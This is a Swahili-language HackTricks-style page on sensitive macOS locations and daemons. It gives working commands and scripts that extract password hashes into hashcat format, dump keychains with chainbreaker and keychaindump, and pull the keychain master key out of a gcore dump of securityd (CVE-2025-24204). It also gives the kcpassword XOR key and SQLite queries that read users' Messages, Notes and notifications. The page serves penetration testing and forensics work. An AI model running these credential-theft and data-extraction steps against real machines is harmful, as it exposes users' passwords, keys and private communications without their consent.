# <span class="translation-source-anchor" id="macos-sensitive-locations--interesting-daemons"></span>Maeneo Nyeti ya macOS na Daemon Zinazovutia

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="passwords"></span>Nywila

### <span class="translation-source-anchor" id="shadow-passwords"></span>Nywila za Shadow

Nywila ya Shadow huhifadhiwa pamoja na usanidi wa mtumiaji katika plists zilizo kwenye **`/var/db/dslocal/nodes/Default/users/`**.\
Mstari mmoja wa amri ufuatao unaweza kutumika kutoa **taarifa zote kuhusu watumiaji** (ikiwemo maelezo ya heshi):

```bash
for l in /var/db/dslocal/nodes/Default/users/*; do if [ -r "$l" ];then echo "$l"; defaults read "$l"; fi; done
```

[**Hati kama hii**](https://gist.github.com/teddziuba/3ff08bdda120d1f7822f3baf52e606c2) au [**hii**](https://github.com/octomagon/davegrohl.git) zinaweza kutumika kubadilisha heshi kuwa **muundo** wa **hashcat**.

Mstari mwingine mmoja wa amri ambao utatoa vitambulisho vya akaunti zote zisizo za huduma katika muundo wa hashcat `-m 7100` (macOS PBKDF2-SHA512):

```bash
sudo bash -c 'for i in $(find /var/db/dslocal/nodes/Default/users -type f -regex "[^_]*"); do plutil -extract name.0 raw $i | awk "{printf \$0\":\$ml\$\"}"; for j in {iterations,salt,entropy}; do l=$(k=$(plutil -extract ShadowHashData.0 raw $i) && base64 -d <<< $k | plutil -extract SALTED-SHA512-PBKDF2.$j raw -); if [[ $j == iterations ]]; then echo -n $l; else base64 -d <<< $l | xxd -p -c 0 | awk "{printf \"$\"\$0}"; fi; done; echo ""; done'
```

Njia nyingine ya kupata `ShadowHashData` ya mtumiaji ni kutumia `dscl`: `` sudo dscl . -read /Users/`whoami` ShadowHashData ``

#### <span class="translation-source-anchor" id="convert-copied-shadowhashdata-on-linux"></span>Badilisha ShadowHashData iliyonakiliwa kwenye Linux

Ikiwa sifa hiyo imenakiliwa kwenye seva pangishi ya Linux ya kuvunja nywila, hifadhi **baiti zake za heksadesimali pekee** (si lebo ya `ShadowHashData:`) katika `shadowhash.hex`. Kwenye Ubuntu, `libplist-utils` hubadilisha plist ya mfumo jozi iliyofasiliwa kuwa XML inayosomeka, bila kutumia `plutil` ya macOS.<sup>[[5]](#references)</sup>

```bash
sudo apt install libplist-utils
xxd -r -p shadowhash.hex > shadowhash.bplist
plistutil -i shadowhash.bplist -o shadowhash.xml -f xml1
```

Katika XML, tumia `iterations` na `salt` na `entropy` za base64 kutoka **`SALTED-SHA512-PBKDF2`**, wala si kithibitishaji tofauti cha SRP. Weka maudhui ya XML ya `<data>` husika katika `salt_b64` na `entropy_b64`. Zifasili kuwa heksadesimali na utengeneze mstari mmoja kama `$ml$<iterations>$<salt_hex>$<entropy_hex>` kwa modi ya Hashcat `7100`. Huku ni kujaribu makisio nje ya mtandao baada ya kupata heshi kwa kutumia ruhusa za juu, si njia ya kupata ufikiaji wa awali au kuongeza marupurupu.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
printf '%s' "$salt_b64" | base64 -d | xxd -p -c 2000
printf '%s' "$entropy_b64" | base64 -d | xxd -p -c 2000
```

### /etc/master.passwd

Faili hii **hutumika tu** wakati mfumo unatambulika ukiwa katika **hali ya mtumiaji mmoja** (hivyo si mara nyingi).

### <span class="translation-source-anchor" id="keychain-dump"></span>Kutupa Maudhui ya Keychain

Kumbuka kwamba unapotumia programu ya usalama **kutupa nywila zilizofasuliwa**, vidokezo kadhaa vitamwomba mtumiaji kuruhusu operesheni hii.

```bash
#security
security dump-trust-settings [-s] [-d] #List certificates
security list-keychains #List keychain dbs
security list-smartcards #List smartcards
security dump-keychain | grep -A 5 "keychain" | grep -v "version" #List keychains entries
security dump-keychain -d #Dump all the info, included secrets (the user will be asked for his password, even if root)
```

Kwenye matoleo ya kisasa ya macOS, hifadhi kuu zinazovutia zaidi kwa kawaida ni **`~/Library/Keychains/login.keychain-db`** na **`/Library/Keychains/System.keychain`**. Ni faili zinazotumia SQLite, lakini ufikiaji wa maandishi wazi bado hudhibitiwa na **`securityd`**: kuiba faili ghafi ya DB hukupa hasa metadata na vipande vya data vilivyosimbwa kwa njia fiche, isipokuwa pia upate nenosiri la mtumiaji, `SystemKey`, au ufunguo mkuu ulio kwenye kumbukumbu.<sup>[[2]](#references)</sup>

### [Keychaindump](https://github.com/juuso/keychaindump)

> [!CAUTION]
> Kwa kuzingatia maoni haya [juuso/keychaindump#10 (maoni)](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760), inaonekana zana hizi hazifanyi kazi tena kwenye Big Sur.

### <span class="translation-source-anchor" id="keychaindump-overview"></span>Muhtasari wa Keychaindump

Zana inayoitwa **keychaindump** imetengenezwa ili kutoa nywila kutoka kwenye keychain za macOS, lakini ina vikwazo kwenye matoleo mapya zaidi ya macOS kama vile Big Sur, kama ilivyoonyeshwa katika [majadiliano](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760). Kutumia **keychaindump** kunahitaji mshambulizi apate ufikiaji na aongeze marupurupu hadi kiwango cha **root**. Zana hutumia ukweli kwamba keychain hufunguliwa kwa chaguomsingi mtumiaji anapoingia, kwa urahisi, na hivyo kuruhusu programu kuifikia bila kuhitaji nenosiri la mtumiaji kila mara. Hata hivyo, mtumiaji akichagua kufunga keychain yake baada ya kila matumizi, **keychaindump** haitafanya kazi.

**Keychaindump** hufanya kazi kwa kulenga mchakato mahususi unaoitwa **securityd**, ambao Apple inaufafanua kama daemon ya uidhinishaji na shughuli za kriptografia, muhimu kwa kufikia keychain. Mchakato wa uchimbaji huhusisha kutambua **Ufunguo Mkuu** unaotokana na nenosiri la kuingia la mtumiaji. Ufunguo huu ni muhimu kwa kusoma faili ya keychain. Ili kupata **Ufunguo Mkuu**, **keychaindump** huchanganua heap ya kumbukumbu ya **securityd** kwa kutumia amri ya `vmmap`, ikitafuta funguo zinazowezekana katika maeneo yaliyowekwa alama ya `MALLOC_TINY`. Amri ifuatayo hutumika kukagua maeneo haya ya kumbukumbu:

```bash
sudo vmmap <securityd PID> | grep MALLOC_TINY
```

Baada ya kutambua funguo kuu zinazowezekana, **keychaindump** hutafuta ruwaza mahususi (`0x0000000000000018`) katika heap zinazoashiria kuwa kitu kinaweza kuwa ufunguo mkuu. Hatua zaidi, zikiwemo kuondoa ufichaji, zinahitajika ili kutumia ufunguo huu, kama ilivyoelezwa katika msimbo chanzo wa **keychaindump**. Wachanganuzi wanaozingatia eneo hili wanapaswa kutambua kwamba data muhimu ya kusimbua keychain imehifadhiwa kwenye kumbukumbu ya mchakato wa **securityd** . Mfano wa amri ya kuendesha **keychaindump** ni:

```bash
sudo ./keychaindump
```

### <span class="translation-source-anchor" id="chainbreaker"></span>mhalifu wa mnyororo

[**Chainbreaker**](https://github.com/n0fate/chainbreaker) inaweza kutoa aina zifuatazo za taarifa kutoka kwa keychain ya macOS kwa njia inayohifadhi uadilifu wa kiuchunguzi:

- Nenosiri la keychain lililofanywa heshi, linalofaa kuvunjwa kwa kutumia [hashcat](https://hashcat.net/hashcat/) au [John the Ripper](https://www.openwall.com/john/)
- Nenosiri za Intaneti
- Nenosiri za Jumla
- Funguo za Faragha
- Funguo za Umma
- Vyeti vya X509
- Dokezo Salama
- Nenosiri za Appleshare

Ikiwa una nenosiri la kufungua keychain, ufunguo mkuu uliopatikana kwa kutumia [volafox](https://github.com/n0fate/volafox) au [volatility](https://github.com/volatilityfoundation/volatility), au faili ya kufungua kama vile SystemKey, Chainbreaker pia itatoa nenosiri la maandishi wazi.

Bila mojawapo ya mbinu hizi za kufungua Keychain, Chainbreaker itaonyesha taarifa nyingine zote zinazopatikana.

#### <span class="translation-source-anchor" id="dump-keychain-keys"></span>**Futa funguo za keychain**

```bash
#Dump all keys of the keychain (without the passwords)
python2.7 chainbreaker.py --dump-all /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-systemkey"></span>**Futa funguo za keychain (pamoja na nenosiri) kwa kutumia SystemKey**

```bash
# First, get the keychain decryption key
# To get this decryption key you need to be root and SIP must be disabled
hexdump -s 8 -n 24 -e '1/1 "%.2x"' /var/db/SystemKey && echo
## Use the previous key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-cracking-the-hash"></span>**Futa funguo za keychain (pamoja na nenosiri) kwa kuvunja heshi**

```bash
# Get the keychain hash
python2.7 chainbreaker.py --dump-keychain-password-hash /Library/Keychains/System.keychain
# Crack it with hashcat
hashcat.exe -m 23100 --keep-guessing hashes.txt dictionary.txt
# Use the key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-memory-dump"></span>**Dumpa funguo za keychain (pamoja na nywila) kwa kutumia dampo la kumbukumbu**

[Fuata hatua hizi](../index.html#dumping-memory-with-osxpmem) ili kufanya **dampo la kumbukumbu**

```bash
#Use volafox (https://github.com/n0fate/volafox) to extract possible keychain passwords
# Unfortunately, Volafox does not support recent macOS versions
python vol.py -i ~/Desktop/show/macosxml.mem -o keychaindump

#Try to extract the passwords using the extracted keychain passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-using-users-password"></span>**Dumpa funguo za keychain (pamoja na nywila) kwa kutumia nywila ya mtumiaji**

Ikiwa unajua nywila ya mtumiaji, unaweza kuitumia **kudampa na kusimbua keychain za mtumiaji huyo**.

```bash
#Prompt to ask for the password
python2.7 chainbreaker.py --dump-all --password-prompt /Users/<username>/Library/Keychains/login.keychain-db
```

### <span class="translation-source-anchor" id="keychain-master-key-via-gcore-entitlement-cve-2025-24204"></span>Ufunguo mkuu wa keychain kupitia haki ya `gcore` (CVE-2025-24204)

macOS 15.0 (Sequoia) ilisafirishwa ikiwa na `/usr/bin/gcore` yenye haki ya **`com.apple.system-task-ports.read`** , hivyo msimamizi yeyote wa eneo husika (au programu hasidi iliyotiwa saini) angeweza kudampa **kumbukumbu ya mchakato wowote hata SIP/TCC ikiwa imetekelezwa**. Kudampa `securityd` hufichua **ufunguo mkuu wa Keychain** katika hali ya maandishi wazi na hukuwezesha kusimbua `login.keychain-db` bila nywila ya mtumiaji.<sup>[[1]](#references)</sup>

**Jaribio la haraka kwenye matoleo hatarishi (15.0–15.2):**

```bash
sudo pgrep securityd        # usually a single PID
sudo gcore -o /tmp/securityd $(pgrep securityd)   # produces /tmp/securityd.<pid>
python3 - <<'PY'
import mmap,re,sys
with open('/tmp/securityd.'+sys.argv[1],'rb') as f:
    mm=mmap.mmap(f.fileno(),0,access=mmap.ACCESS_READ)
    for m in re.finditer(b'\x00\x00\x00\x00\x00\x00\x00\x18.{96}',mm):
        c=m.group(0)
        if b'SALTED-SHA512-PBKDF2' in c: print(c.hex()); break
PY $(pgrep securityd)
```
Weka ufunguo wa heksadesimali uliotolewa kwenye Chainbreaker (`--key <hex>`) ili kusimbua keychain ya kuingia. Apple iliondoa haki hiyo katika **macOS 15.3+**, kwa hivyo hii hufanya kazi tu kwenye matoleo ya Sequoia ambayo hayajapachikwa viraka au mifumo iliyobakiza programu bainari iliyo hatarini.

### kcpassword

Faili ya **kcpassword** huhifadhi **nywila ya kuingia ya mtumiaji**, lakini tu ikiwa mmiliki wa mfumo **amewezesha kuingia kiotomatiki**. Kwa hiyo, mtumiaji ataingia kiotomatiki bila kuulizwa nywila (jambo ambalo si salama sana).

Nywila huhifadhiwa kwenye faili **`/etc/kcpassword`** ikiwa imesimbwa kwa XOR kwa kutumia ufunguo **`0x7D 0x89 0x52 0x23 0xD2 0xBC 0xDD 0xEA 0xA3 0xB9 0x1F`**. Ikiwa nywila ya mtumiaji ni ndefu kuliko ufunguo, ufunguo utatumika tena.\
Hii hurahisisha sana kurejesha nywila, kwa mfano kwa kutumia hati kama [**hii hapa**](https://gist.github.com/opshope/32f65875d45215c3677d).

## <span class="translation-source-anchor" id="interesting-information-in-databases"></span>Taarifa za Kuvutia katika Hifadhidata

### <span class="translation-source-anchor" id="messages"></span>Ujumbe

```bash
sqlite3 $HOME/Library/Messages/chat.db .tables
sqlite3 $HOME/Library/Messages/chat.db 'select * from message'
sqlite3 $HOME/Library/Messages/chat.db 'select * from attachment'
sqlite3 $HOME/Library/Messages/chat.db 'select * from deleted_messages'
sqlite3 $HOME/Suggestions/snippets.db 'select * from emailSnippets'
```

### <span class="translation-source-anchor" id="notifications"></span>Arifa

Kabla ya **Sequoia**, kwa kawaida unaweza kupata hifadhi ya Kituo cha Arifa katika **`$(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/db2/db`**. Katika **Sequoia+** , Apple ilihamishia kwenye kontena la kikundi linalolindwa na TCC, **`$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db`**.

Taarifa nyingi zinazovutia zimehifadhiwa ndani ya safu wima za **blob** , kwa hivyo utahitaji kutoa maudhui hayo na kuyabadilisha yawe katika umbo linalosomeka na binadamu (`plutil -p -`, `strings`, au kichanganuzi kidogo). Mifano ya uchunguzi wa haraka:

```bash
# Legacy location (older releases / affected builds)
DA=$(getconf DARWIN_USER_DIR)
strings "$DA/com.apple.notificationcenter/db2/db" | grep -i -A4 slack
sqlite3 "$DA/com.apple.notificationcenter/db2/db"   "select hex(data) from record order by delivered_date desc limit 1;" | xxd -r -p - | plutil -p -

# Sequoia+ location (TCC-protected)
sqlite3 "$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db"   "select app_identifier, presented, datetime(delivered_date+978307200,'unixepoch'), hex(data) from record order by delivered_date desc limit 5;"
```

#### <span class="translation-source-anchor" id="recent-privacy-issues-notificationcenter-db"></span>Masuala ya hivi karibuni ya faragha (hifadhidata ya NotificationCenter)

- Katika macOS **14.7–15.1** , Apple ilihifadhi maudhui ya mabango katika SQLite ya `db2/db` bila kuyaficha ipasavyo. CVE **CVE-2024-44292/44293/40838/54504** ziliruhusu mtumiaji yeyote wa eneo husika kusoma maandishi ya arifa za watumiaji wengine kwa kufungua tu hifadhidata (bila kidokezo cha TCC).<sup>[[3]](#references)</sup>
- Apple ilipunguza hatari hii kwa kuhamishia hifadhidata kwenye `group.com.apple.usernoted` na kuilinda kwa TCC katika matoleo mapya zaidi ya Sequoia, kwa hivyo kwenye mifumo ya sasa kwa kawaida unahitaji muktadha sahihi wa mtumiaji au njia ya kukwepa TCC ili kuisoma.<sup>[[4]](#references)</sup>
- Kwenye vifaa vya zamani, nakili faili za `db`, `db-wal`, na `db-shm` pamoja kabla ya kusasisha au kuwasha upya ikiwa unataka kuhifadhi mabaki ya ushahidi.

### <span class="translation-source-anchor" id="notes"></span>Vidokezo

**Maelezo** ya watumiaji yanaweza kupatikana kwenye `~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`

```bash
sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite .tables

# ZICNOTEDATA.ZDATA is usually a gzip-compressed protobuf blob
for i in $(sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select Z_PK from ZICNOTEDATA;"); do sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select writefile('body1.gz.z', ZDATA) from ZICNOTEDATA where Z_PK = '$i';"; zcat body1.gz.z ; done
```

Ikiwa amri fupi iliyo hapo juu ina kelele nyingi, hamisha `ZICNOTEDATA.ZDATA`, ifungue kwa gunzip, kisha uchanganue protobuf: kwa kawaida hii inaaminika zaidi kuliko kutumia `strings` moja kwa moja kwenye SQLite.

### <span class="translation-source-anchor" id="background-tasks--login-items"></span>Kazi za Chinichini / Vipengee vya Kuingia

Tangu **Ventura**, vipengee vya kuingia vilivyoidhinishwa na watumiaji na baadhi ya kazi za chinichini hufuatiliwa katika hifadhi za **BTM** kama vile **`~/Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm`** na akiba ya mfumo yenye matoleo kache ya mfumo yenye matoleo **`/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v<xx>.btm`**.

Faili hizi ni muhimu kwa kutambua haraka mbinu za kudumu, zana saidizi na baadhi ya vipengee vya chinichini vinavyodhibitiwa na MDM:

```bash
plutil -p ~/Library/Application\ Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm | head -100
sfltool dumpbtm
```

Kwa maelezo kuhusu mbinu za kudumu na mambo ya ndani ya BTM, angalia [ukurasa wa maeneo ya uanzishaji kiotomatiki](../../macos-auto-start-locations.md#login-items) na [maelezo ya Usimamizi wa Kazi za Chinichini](../macos-security-protections/README.md#background-tasks-management).

## <span class="translation-source-anchor" id="preferences"></span>Mapendeleo

Katika programu za macOS, mapendeleo hupatikana kwenye **`$HOME/Library/Preferences`** , na katika iOS hupatikana kwenye `/var/mobile/Containers/Data/Application/<UUID>/Library/Preferences`.

Katika macOS, zana ya CLI **`defaults`** inaweza kutumiwa **kubadilisha faili ya Mapendeleo**.

**`/usr/sbin/cfprefsd`** inadai umiliki wa huduma za XPC `com.apple.cfprefsd.daemon` na `com.apple.cfprefsd.agent`, na inaweza kuitwa kutekeleza vitendo kama vile kubadilisha mapendeleo.

## <span class="translation-source-anchor" id="opendirectory-permissionsplist"></span>OpenDirectory ruhusa.plist

Faili ya `/System/Library/OpenDirectory/permissions.plist` ina ruhusa zinazotumika kwa sifa za nodi na inalindwa na SIP.\
Faili hii hutoa ruhusa kwa watumiaji mahususi kwa UUID (si uid) ili waweze kufikia taarifa nyeti kama vile `ShadowHashData`, `HeimdalSRPKey` na `KerberosKeys`, miongoni mwa nyingine:

```xml
[...]
<key>dsRecTypeStandard:Computers</key>
<dict>
	<key>dsAttrTypeNative:ShadowHashData</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
	<key>dsAttrTypeNative:KerberosKeys</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
[...]
```

## <span class="translation-source-anchor" id="system-notifications"></span>Arifa za Mfumo

### <span class="translation-source-anchor" id="darwin-notifications"></span>Arifa za Darwin

Daemon kuu ya arifa ni **`/usr/sbin/notifyd`**. Ili kupokea arifa, wateja lazima wajisajili kupitia lango la Mach `com.apple.system.notification_center` (zikague kwa `sudo lsmp -p <pid notifyd>`). Daemon inaweza kusanidiwa kupitia faili ya `/etc/notify.conf`.

Majina yanayotumiwa kwa arifa ni majina ya kipekee katika mfumo wa reverse DNS; arifa inapotumwa kwa mojawapo, mteja au wateja walioonyesha kuwa wanaweza kuishughulikia wataipokea.

Inawezekana kutupa hali ya sasa (na kuona majina yote) kwa kutuma ishara ya SIGUSR2 kwa mchakato wa notifyd na kusoma faili iliyozalishwa: `/var/run/notifyd_<pid>.status`:

```bash
ps -ef | grep -i notifyd
    0   376     1   0 15Mar24 ??        27:40.97 /usr/sbin/notifyd

sudo kill -USR2 376

cat /var/run/notifyd_376.status
[...]
pid: 94379   memory 5   plain 0   port 0   file 0   signal 0   event 0   common 10
  memory: com.apple.system.timezone
  common: com.apple.analyticsd.running
  common: com.apple.CFPreferences._domainsChangedExternally
  common: com.apple.security.octagon.joined-with-bottle
[...]
```

### <span class="translation-source-anchor" id="distributed-notification-center"></span>Kituo cha Arifa Zilizosambazwa

**Kituo cha Arifa Zilizosambazwa** , ambacho programu yake kuu ya jozi ni **`/usr/sbin/distnoted`**, ni njia nyingine ya kutuma arifa. Hutoa baadhi ya huduma za XPC na hufanya ukaguzi fulani ili kujaribu kuthibitisha wateja.

### <span class="translation-source-anchor" id="apple-push-notifications-apn"></span>Arifa za Push za Apple (APN)

Katika hali hii, programu zinaweza kujisajili kwa **mada**. Mteja atazalisha tokeni kwa kuwasiliana na seva za Apple kupitia **`apsd`**.\
Kisha, watoa huduma watakuwa pia wametengeneza tokeni na wataweza kuunganishwa na seva za Apple ili kutuma ujumbe kwa wateja. Ujumbe huu utapokelewa ndani ya kifaa na **`apsd`** , ambayo itasambaza arifa kwa programu inayoisubiri.

Mapendeleo yako katika `/Library/Preferences/com.apple.apsd.plist`.

Kuna hifadhidata ya ndani ya ujumbe katika macOS kwenye `/Library/Application\ Support/ApplePushService/aps.db` na katika iOS kwenye `/var/mobile/Library/ApplePushService`. Ina majedwali 3: `incoming_messages`, `outgoing_messages` na `channel`.

```bash
sudo sqlite3 /Library/Application\ Support/ApplePushService/aps.db
```

Pia inawezekana kupata maelezo kuhusu daemon na miunganisho kwa kutumia:

```bash
/System/Library/PrivateFrameworks/ApplePushService.framework/apsctl status
```

## <span class="translation-source-anchor" id="user-notifications"></span>Arifa za Mtumiaji

Hizi ni arifa ambazo mtumiaji anapaswa kuziona kwenye skrini:

- **`CFUserNotification`**: API hizi hutoa njia ya kuonyesha ujumbe kwenye dirisha ibukizi kwenye skrini.
- **Bodi ya Matangazo**: Hii huonyesha kwenye iOS bango linalotoweka na kuhifadhiwa katika Kituo cha Arifa.
- **`NSUserNotificationCenter`**: Huduma ya zamani ya kituo cha arifa kwenye macOS. Katika matoleo ya zamani, hifadhidata kwa kawaida huwa katika `/var/folders/<user temp>/0/com.apple.notificationcenter/db2/db`; kuanzia Sequoia na matoleo ya baadaye, ilihamishiwa kwenye `~/Library/Group Containers/group.com.apple.usernoted/db2/db`.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [HelpNetSecurity – haki ya macOS gcore iliruhusu kutoa ufunguo mkuu wa Keychain (CVE-2025-24204)](https://www.helpnetsecurity.com/2025/09/04/macos-gcore-vulnerability-cve-2025-24204/)
- [2] [Usalama wa Mfumo wa Apple – Ulinzi wa data ya Keychain](https://support.apple.com/guide/security/keychain-data-protection-secb0694df1a/web)
- [3] [Rapid7 – Ufichuaji wa SQLite wa Kituo cha Arifa (CVE-2024-44292 na nyinginezo)](https://www.rapid7.com/db/vulnerabilities/apple-osx-notificationcenter-cve-2024-44292/)
- [4] [9to5Mac – Apple yashughulikia wasiwasi wa faragha kuhusu hifadhidata ya Kituo cha Arifa katika macOS Sequoia](https://9to5mac.com/2024/09/01/security-bite-apple-addresses-privacy-concerns-around-notification-center-database-in-macos-sequoia/)
- [5] [SRA Labs – Kuvunja nywila za macOS](https://labs.sra.io/posts/macospasswordcracking)
- [6] [Hashcat: mifano ya heshi – macOS v10.8+ (PBKDF2-SHA512)](https://hashcat.net/wiki/doku.php?id=example_hashes)

{{#include ../../../banners/hacktricks-training.md}}
